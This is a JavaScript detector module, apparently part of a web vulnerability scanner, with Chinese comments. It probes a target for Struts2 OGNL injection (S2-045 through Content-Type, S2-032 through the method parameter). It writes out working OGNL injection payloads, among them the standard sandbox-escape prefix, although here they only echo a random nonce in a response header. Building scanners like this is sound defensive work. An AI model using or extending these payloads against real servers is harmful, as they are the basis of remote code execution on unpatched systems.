// detectors/struts.js —— Struts2 OGNL 注入（S2-045 Content-Type / S2-032 method 参数）
//
// 只做「无害自证」：注入的 OGNL 表达式不执行任何系统命令，只把本次随机 nonce 写进响应头 X-Fs-Token。
// 判定要求响应头里出现这个本次随机 nonce —— 目标不会自己产生它，所以不会误报；
// 目标不回显就判不中（漏报），notes 里会说明原因。
//
//   S2-045（CVE-2017-5638）：Content-Type 里放 OGNL（multipart 解析报错时求值）
//   S2-032（CVE-2016-3081）：query 里 method:<OGNL>,1（DMI 动态方法调用）
//
// 先提权（DEFAULT_MEMBER_ACCESS + 清空 OgnlUtil 的排除包/类），再调 HttpServletResponse.addHeader 写 nonce。
// 沙箱内无网络，无法做真实目标回归；判中条件只看 nonce 回显，因此边界是「可能漏报、不会误报」。

export const meta = {
  id: "struts",
  name: "Struts2 OGNL 注入（S2-045 / S2-032）",
  order: 25,
  tech: "Struts2",
  techId: "struts",
  summary: "Content-Type / method 参数注入 OGNL，往响应头写随机 nonce，回显该 nonce 才判定（不执行命令）",
};

const HDR = "X-Fs-Token";

export function applicable() {
  return { ok: true, reason: "任意报文均可探测（原路径补 POST 与 query 两种注入点）" };
}

function nonce() {
  try {
    const s = floatsuite.crypto.randomString(10, "abcdefghijklmnopqrstuvwxyz0123456789");
    if (typeof s === "string" && s) return "fs" + s.toLowerCase();
  } catch (e) {}
  return "fs" + Math.floor(Math.random() * 1e12).toString(36);
}

function urlEnc(s) {
  try {
    const r = floatsuite.encoding.urlEncode(String(s));
    if (typeof r === "string") return r;
  } catch (e) {}
  try {
    return encodeURIComponent(String(s));
  } catch (e) {
    return String(s);
  }
}

// 提权前缀（S2-045 标准写法）：先把沙箱成员访问放开，再清空 OgnlUtil 排除的包与类
const ESCALATE =
  "(#nike='multipart/form-data')" +
  ".(#dm=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS)" +
  ".(#_memberAccess?(#_memberAccess=#dm):((#container=#context['com.opensymphony.xwork2.ActionContext.container'])" +
  ".(#ognlUtil=#container.getInstance(@com.opensymphony.xwork2.ognl.OgnlUtil@class))" +
  ".(#ognlUtil.getExcludedPackageNames().clear()).(#ognlUtil.getExcludedClasses().clear())" +
  ".(#context.setMemberAccess(#dm))))";

// S2-045：Content-Type 头里的 OGNL
function ctypePayload(n) {
  return (
    "%{" +
    ESCALATE +
    ".(#resp=@org.apache.struts2.ServletActionContext@getResponse())" +
    ".(#resp.addHeader('" +
    HDR +
    "','" +
    n +
    "'))}"
  );
}

// S2-032：query 里的 method:<OGNL>,1
function methodQuery(n) {
  const expr =
    "#_memberAccess=@ognl.OgnlContext@DEFAULT_MEMBER_ACCESS" +
    ",#res=@org.apache.struts2.ServletActionContext@getResponse()" +
    ",#res.addHeader('" +
    HDR +
    "','" +
    n +
    "')" +
    ",1";
  return "method:" + urlEnc(expr);
}

function hasNonce(r, n) {
  let v = "";
  try {
    v = r && typeof r.header === "function" ? String(r.header(HDR) || "") : "";
  } catch (e) {
    v = "";
  }
  return v.toLowerCase().indexOf(n) >= 0;
}

function headerText(r) {
  try {
    return r && typeof r.header === "function" ? String(r.header(HDR) || "") : "";
  } catch (e) {
    return "";
  }
}

export async function run(env) {
  const t = env.target;
  const n = nonce();
  const findings = [];
  const notes = [];

  // ── ① S2-045：Content-Type 注入 ─────────────────────────────
  env.progress(5, 100, "S2-045 Content-Type 探测");
  const boundary = "fsBoundary" + n;
  const body =
    "--" +
    boundary +
    "\r\nContent-Disposition: form-data; name=\"fs\"; filename=\"fs\"\r\n\r\nfs\r\n--" +
    boundary +
    "--\r\n";
  const r1 = await env.send({
    method: "POST",
    headers: { "Content-Type": ctypePayload(n) },
    body: body,
  });
  if (r1.ok && hasNonce(r1, n)) {
    findings.push({
      detector: meta.id,
      detectorName: meta.name,
      severity: "critical",
      confidence: "confirmed",
      title: "Struts2 OGNL 注入（S2-045 CVE-2017-5638）",
      detail:
        "向 " +
        t.method +
        " " +
        t.url +
        " 发送带 OGNL 表达式的 Content-Type 头，目标在 multipart 解析报错时求值并执行了 OGNL，" +
        "把本次随机 nonce 写入响应头 " +
        HDR +
        "。该注入点可进一步执行系统命令（本检测只写响应头，不执行命令）。",
      evidence:
        "注入点：Content-Type\n随机 nonce：" +
        n +
        "\n响应头 " +
        HDR +
        ": " +
        headerText(r1) +
        "\n响应状态：" +
        r1.status,
    });
  } else {
    notes.push(
      "S2-045 未命中：Content-Type 注入后响应头未出现 nonce（HTTP " +
        (r1.ok ? r1.status : r1.error || "请求失败") +
        "）"
    );
  }

  // ── ② S2-032：method 参数注入 ───────────────────────────────
  if (env.cancelled && env.cancelled()) {
    notes.push("任务已取消，S2-032 未探测");
    env.progress(100, 100, "Struts2 检测中断");
    return { findings, notes };
  }
  env.progress(45, 100, "S2-032 method 参数探测");
  const q = methodQuery(n) + (t.query ? "&" + t.query : "");
  const r2 = await env.send({ query: q });
  if (r2.ok && hasNonce(r2, n)) {
    findings.push({
      detector: meta.id,
      detectorName: meta.name,
      severity: "critical",
      confidence: "confirmed",
      title: "Struts2 OGNL 注入（S2-032 CVE-2016-3081）",
      detail:
        "向 " +
        t.method +
        " " +
        t.url +
        " 追加 method:<OGNL>,1 参数，目标开启了动态方法调用（DMI）并求值执行了 OGNL，" +
        "把本次随机 nonce 写入响应头 " +
        HDR +
        "。该注入点可进一步执行系统命令（本检测只写响应头，不执行命令）。",
      evidence:
        "注入点：query method: 参数\n随机 nonce：" +
        n +
        "\n响应头 " +
        HDR +
        ": " +
        headerText(r2) +
        "\n响应状态：" +
        r2.status,
    });
  } else {
    notes.push(
      "S2-032 未命中：method 参数注入后响应头未出现 nonce（HTTP " +
        (r2.ok ? r2.status : r2.error || "请求失败") +
        "）"
    );
  }

  if (!findings.length) {
    notes.push("两种注入点都未回显随机 nonce —— 目标可能已修复、未启用 DMI / multipart，或响应头被改写（不判命中，避免误报）");
  }

  env.progress(100, 100, "Struts2 检测完成");
  return { findings, notes };
}
